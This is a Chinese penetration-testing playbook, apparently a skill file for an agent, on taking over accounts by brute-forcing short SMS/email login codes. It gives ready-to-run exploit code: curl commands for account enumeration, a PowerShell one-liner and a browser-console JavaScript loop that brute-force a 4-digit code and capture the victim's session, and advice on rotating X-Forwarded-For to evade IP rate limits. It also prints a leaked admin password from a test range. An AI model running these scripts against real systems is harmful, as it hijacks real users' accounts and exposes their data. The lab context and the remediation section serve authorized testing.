# 认证绕过 — 验证码可爆破导致的任意用户登录 / Account Takeover via Brute-forced OTP

> Companion to [SKILL.md](认证绕过-AuthBypass.md) 的 §4 BRUTE FORCE BYPASS 与 "2FA Code Brute Force"。主题：**只凭"手机号/邮箱 + 验证码"登录的接口，验证码能被穷举，最终以任意受害者身份登录（账号接管）**。本篇给出一条从"发现"到"拿到会话"的完整测试方法、每步判据与完成标准。

范围：本文件只覆盖**验证码这一条路径**。其他成因（前端泄露凭据、未鉴权接口泄露口令、JWT 可伪造、密码重置越权、流程跳步）见 04-前端JS与API信息收集、33-API信息收集、36-401-403绕过、23-JWT与令牌攻击 —— 测试顺序上，那些"0 成本"路径要先走完，见 §2 第 7 步。

---

## 1. 漏洞定义与归类

一句话原理：**手机号/邮箱是公开信息，验证码位数又短，服务端还不记失败次数** —— "证明你是谁"这一步被穷举掉，攻击者直接用受害者账号登录。

成立三前提（逐条确认，缺一不成立）：

| 前提 | 判据 |
|---|---|
| 登录只凭 手机号/邮箱 + 验证码 | 无密码、无图形验证码、无设备指纹、无风控 |
| 验证码可穷举 | 位数短（4 位 = 10⁴ ≈ 13.3 bit 熵；6 位 = 10⁶ ≈ 20 bit）；或随机性不足（递增 / 时间型 / 弱 PRNG） |
| 校验失败无代价 | 不限次数、不锁定、不加验证码、不延时、失败不消耗码 |

归类（链接均实测可访问）：

| 归类 | 编号与出处 |
|---|---|
| OWASP Top 10 2021 | **A07:2021 Identification and Authentication Failures**（原文列举 "permits brute force or other automated attacks"、"no protection against automated attacks"）https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/ |
| OWASP WSTG v4.2 | **WSTG-ATHN-03 Testing for Weak Lock Out Mechanism** https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/03-Testing_for_Weak_Lock_Out_Mechanism |
| CWE（主） | **CWE-307 Improper Restriction of Excessive Authentication Attempts** https://cwe.mitre.org/data/definitions/307.html |
| CWE（关联） | CWE-799 Improper Control of Interaction Frequency https://cwe.mitre.org/data/definitions/799.html ；CWE-204 Observable Response Discrepancy（账号枚举）https://cwe.mitre.org/data/definitions/204.html |

---

## 2. 测试方法（按序执行，每步都要有判据）

### 第 1 步 摸清登录流程，定"打哪个接口"

```bash
curl -s http://T/login.html                       # 登录页：有没有密码框 / 图形验证码
curl -s http://T/js/common.js                     # 前端 JS：登录接口、发码接口、字段名
```

判据：拿到 **发码接口** 与 **登录接口** 及参数名（`phone`/`code`、`mobile`/`captcha` …）。

> 本机靶场实例：`POST /api/send-sms`、`POST /api/login`。

### 第 2 步 找账号枚举 oracle（先知道"打谁"）

同一路径对"存在 / 不存在"的账号返回不同文案，就是 oracle：

```bash
# ① 登录接口报错差异（示例：存在 → "验证码错误"；不存在 → "账号或验证码错误"）
curl -s -X POST http://T/api/login -H 'Content-Type: application/json' -d '{"phone":"已知号","code":"123456"}'
curl -s -X POST http://T/api/login -H 'Content-Type: application/json' -d '{"phone":"随机号","code":"123456"}'

# ② 注册接口回显（存在 → "该手机号已注册"）
curl -s -X POST http://T/api/register -H 'Content-Type: application/json' \
  -d '{"phone":"已知号","code":"000000","nickname":"x"}'
```

判据：文案 / 状态码 / 耗时任一不同即存在枚举（CWE-204）。统一模糊回复才是正确做法。
若接口不回显账号状态，就直接对**业务上确定存在的账号**（如管理员公开邮箱）施测。

### 第 3 步 实测验证码位宽（4 → 5 → 6，别信前端）

前端 `maxlength` / placeholder 只是提示，不代表服务端生成几位。**空间从小到大跑，命中即停**：

- 4 位 = 10⁴（本机 ≈ 3~6 秒）→ 先跑它
- 不中再 5 位 = 10⁵（≈ 1 分钟）→ 6 位 = 10⁶（≈ 10 分钟，先提并发）

```powershell
# 一条命令：发码 → 4 位空间爆破 → 命中即回传会话（实测 8.8s / 第 9376 次命中）
$b='http://T';$s=New-Object Microsoft.PowerShell.Commands.WebRequestSession
Invoke-RestMethod -Uri "$b/api/send-sms" -Method POST -ContentType 'application/json' -Body '{"phone":"13800138000"}'
foreach($n in 0..9999){$c=$n.ToString('0000')
  $r=Invoke-RestMethod -Uri "$b/api/login" -Method POST -ContentType 'application/json' `
    -Body ('{"phone":"13800138000","code":"'+$c+'"}') -WebSession $s
  if($r.code -eq 0){"CODE=$c";$s.Cookies.GetCookies($b)|%{"$($_.Name)=$($_.Value)"};break}}
```

要点：**码必须零填充**（`0001` 不是 `1`），否则字符串比较匹配不上；**命中即 `break`**，并在命中那一次就把会话收下来。

> 想**全程不用工具**（浏览器 Console 粘一段即跑）的复现见 §3。

### 第 4 步 量化测"有没有锁"（200+ 次，别用小样本）

```bash
time for i in $(seq 200); do curl -s -X POST http://T/api/login \
  -H 'Content-Type: application/json' -d '{"phone":"已知号","code":"000000"}'; echo; done | sort | uniq -c
```

判据：200 次同一条报错、无 `429`、无锁定、无图形验证码 → 无限流。参考量级：本机单连接 500+ req/s，24 线程 1500~1900 req/s 仍不触发任何限制。

**这只是中间结论，不是漏洞结论** —— 必须继续到命中并拿到会话（见 §3）。
若限流随 IP 变化、`X-Forwarded-For`/`X-Real-IP` 可改 → 按主手册 §4 "IP-Based Lockout Bypass" 轮换 IP。

### 第 5 步 用命中的会话验证接管

```bash
curl -s -H "Cookie: <命中时的会话>" http://T/api/me      # 或 -H "Authorization: Bearer <token>"
curl -s -H "Cookie: <命中时的会话>" http://T/api/notes
```

判据：返回 200 且数据属于**受害者账号**（角色 / 邮箱 / 业务数据）→ **任意用户登录成立**。

### 第 6 步 边界验证（决定危害等级与修复清单）

| 项 | 做法 | 结论含义 |
|---|---|---|
| 码是否绑定手机号 | 先给**无关手机号**发码，再对目标账号打满全空间 | 全不中 = 绑定；中间命中 = 未绑定，给任意号发码即可登录任何人（最严重） |
| 是否一次性 | 命中后立刻复用同一码 3 次 | 全失败 = 一次性（命中即消耗） |
| 失败是否消耗码 | 几千次错码后正确码仍能命中 | 能命中 = 不消耗，佐证"无锁定" |
| 有效期 | 看响应 `expireIn` 与实际失效时间 | 有效期越长，攻击窗口越大 |
| 万能码 / 明文回显 / 前端校验 | 12 个常见码（000000/123456…）；响应/Cookie 里搜码；删掉 code 参数重放 | 命中任一项都是独立的利用路径 |
| 发码接口自身 | 无图形验证码？可无限重发？ | 决定爆破成本与短信轰炸危害 |

### 第 7 步 顺路测"更低成本的路径"

验证码爆破是"要花算力"的那一档。同一目标往往还有**0 成本**的入口，测试时一并走：登录页 HTML 注释 / JS / 备份文件里泄露的凭据，未鉴权或越权接口返回的 `password_plain` / `internal_token`，可伪造的 JWT。

> 对照实例（同机另一个靶场，2026-10-13 实测）：登录页 HTML 注释直接写了 `admin@yunqi-cloud.com / Yunqi@Admin2026`；未鉴权的 `GET /api/v1/users` 返回 69 人全量数据，每人带 `password_plain`、`id_card`、`bank_card`、`internal_token`。用泄露口令实测登录 `admin@`、`user002@`、`user050@` 全部成功 —— **任意用户登录，不需要爆破**。

### 第 8 步 记录指标

命中值、尝试次数、耗时、req/s、会话用途。结论必须带数字，不能只有形容词。

---

## 3. 浏览器最直观验证（零工具，Console 粘一段即跑）

不用 Burp、不用脚本，只靠一个浏览器就能把"任意用户登录"演完整。

**第 1 步** 打开 `http://localhost:5000/login.html`（先别登录，能看到登录页即可），按 `F12` → Console。

**第 2 步** 把下面整段代码粘贴进 Console 回车（两处 `13800138000` 换成受害者手机号）：

```js
(async () => {
  const post = (u, b) => fetch(u, {method:'POST',
    headers:{'Content-Type':'application/json'},
    body: JSON.stringify(b)}).then(r => r.json());

  await post('/api/send-sms', {phone:'13800138000'});           // 先发一条码，让服务端生成并保存
  const t0 = performance.now();

  for (let n = 0; n < 10000; n++) {                             // 4 位空间 10⁴；6 位改成 1000000
    const code = String(n).padStart(4,'0');                     // 必须零填充
    const r = await post('/api/login', {phone:'13800138000', code});
    if (r.code === 0) {
      console.log(`✔ 命中验证码 ${code}，尝试 ${n+1} 次，耗时 ${((performance.now()-t0)/1000).toFixed(1)}s，正在进入受害者账号...`);
      location.href = '/dashboard.html';                        // 用命中的会话直接进后台
      return;
    }
    console.log(`✘ ${code} 验证码未命中`);                       // ← 每试一个都打印
  }
  console.log('✘ 未命中');
})();
```

**看到什么说明漏洞成立**

- 控制台几秒内打出 `✔ 命中验证码，尝试 2xxx 次，耗时 2.0s` —— 4 位验证码被穷举，全程没有任何锁定 / 限流 / 图形验证码拦截；
- 页面自动跳转进 `/dashboard.html` —— 注意这个页面**未登录时直接访问会被 302 弹回登录页**，现在却直接进去了（会话已建立 = 账号接管成立）；
- 可选佐证：`F12 → Application → Cookies` 出现 `connect.sid`；或 Console 跑 `fetch('/api/me').then(r => r.status)` 返回 200。

**注意**

- 顺序 `await` 比多线程脚本慢（示例 2xxx 次 ≈ 2 s），**跑得慢不等于没漏洞**；
- 循环里那行 `✘ ${code} 验证码未命中` 是**给演示/录屏用的**（能逐条看到穷举过程），但它会刷出上万条日志并拖慢循环，只想看结果就删掉它；
- **命中即消耗**：这段跑完码就失效了，别指望"先取码、再去浏览器手输"；
- 位数按目标改：4 位用 `padStart(4,'0')` + 上限 `10000`；6 位用 `padStart(6,'0')` + 上限 `1000000`，**先小后大，别一上来压 10⁶**。

---

## 4. 完成标准 / Definition of Done（不许停在半路）

**只有三步齐了才算测出"验证码可爆破导致的任意用户登录"**：

1. 爆破**命中**一个真实验证码；
2. 命中的**那一次请求**回传会话（`Set-Cookie` / `token`）；
3. 用该会话访问**受害者账号数据**返回成功。

只报告"无频率限制，可爆破"属于**未完成的中间结论**，不能写进报告结论栏。

停止 / 继续的判定 —— 按位宽算收敛，不靠感觉：

| 位宽 | 空间 | 本机实测 ≈1700 req/s（24 线程） | 处置 |
|---|---|---|---|
| 4 位 | 10⁴ | 3~6 秒 | 必须跑完到命中 |
| 5 位 | 10⁵ | 约 1 分钟 | 必须跑完到命中 |
| 6 位 | 10⁶ | 约 10 分钟；提并发（50~100 线程）更快 | 先提并发；≥30 分钟仍不收敛才允许放弃，且必须记录实测速率与预计耗时 |

---

## 5. 常见误判（实测逐条踩过）

1. **拿"连续 15 次错码无 429"当结论** —— 样本太小，只说明"前 15 次没触发"。正确做法：先 200+ 次统计报错分布，**再继续跑满当前位宽全空间直到命中**；判据用"命中/未命中"，不是"打了多少次"。
2. **凭前端 `maxlength=6` 推断"6 位纯数字码可暴破"** —— 位宽必须实测（4→5→6 分段跑）；4 位只花几秒，别跳级、别只写推断。
3. **拿 12 个常见字典码全 401 就说"无万能码"** —— 字典命中率低不等于不存在；万能码只是加分项，不构成结论。
4. **用不存在的手机号验码得"全 401"** —— 服务端先查账号后验码，永远进不到验码分支，是假阴性（见第 6 步）。
5. **只测验证码路径就收工** —— 漏掉了 §2 第 7 步那些 0 成本入口（泄露凭据 / 未鉴权接口），它们往往才是最快的"任意用户登录"。
6. **结论里只有形容词没有数字** —— 必须附 req/s、尝试次数、耗时、命中值、会话用途。

---

## 6. 影响与修复 / Impact & Fix

**影响**：任意用户登录 → 账号接管。若枚举出的是管理角色，等于后台全量数据（用户资料、客户通讯录、财务记录）一次性外泄；配合越权/接口滥用可横向扩散。

**修复**（缺一条都还能被绕过）：

1. 验证码 **6 位以上**、由 CSPRNG 生成（`crypto.randomInt`，不要 `Math.random`）。
2. 校验失败计数：**账号 + IP 双维度**，同一账号同一码最多 3~5 次，超出即作废并需重新发码。
3. 触发阈值后加图形验证码 / 指数退避 / 临时锁定（锁定逻辑要写对，别做成"9 次一循环"）。
4. 发码接口自身限流（同一号码 60s 一条、每日上限）+ 图形验证码，防止被当作免费短信机。
5. 验证码 5 分钟内有效、一次性、使用后立即失效；错误文案对"账号存在/不存在"统一模糊。
6. IP 限流不要只信任 `X-Forwarded-For`（见主手册 §4）。

---

## 7. 实测案例 / Verified Case

**NoteCloud 本地靶场（Express；下列数据实测于 3000 端口，同一靶场另有实例监听 5000，§3 的浏览器复现即在 5000）**

```text
POST /api/send-sms  {"phone":"13800138000"}                  -> {"code":0,...,"expireIn":600}   无图形验证码、可连续重发
POST /api/login     {"phone":"13800138000","code":"xxxx"}    -> {"code":401,"message":"验证码错误"}
POST /api/register  {"phone":"13800138000",...}              -> {"code":400,"message":"该手机号已注册"}   ← 账号枚举 oracle
```

- 4 位码空间 0000–9999，无频率限制：24 线程 1516~1795 req/s，命中前连续 4972 次错误码全部同一条报错、无锁定。
- 多次实测命中值：`4942`（2.8 s）、`5103`、`2119`（1.4 s）、`9376`（8.8 s）。
- 命中即登录成功：`{"code":0,"message":"登录成功","data":{"id":1,"nickname":"系统管理员"}}`；用回传会话访问 `/api/me` 得到 `role: admin`、`admin@notcloud.cn` 及全部笔记（含客户联系表、财务审批记录）。
- 同码二次登录 → `{"code":401,"message":"验证码错误"}`（一次性）。
- 给无关手机号发码后打满目标账号空间 → 10000 次全部失败 → **码与手机号绑定**。
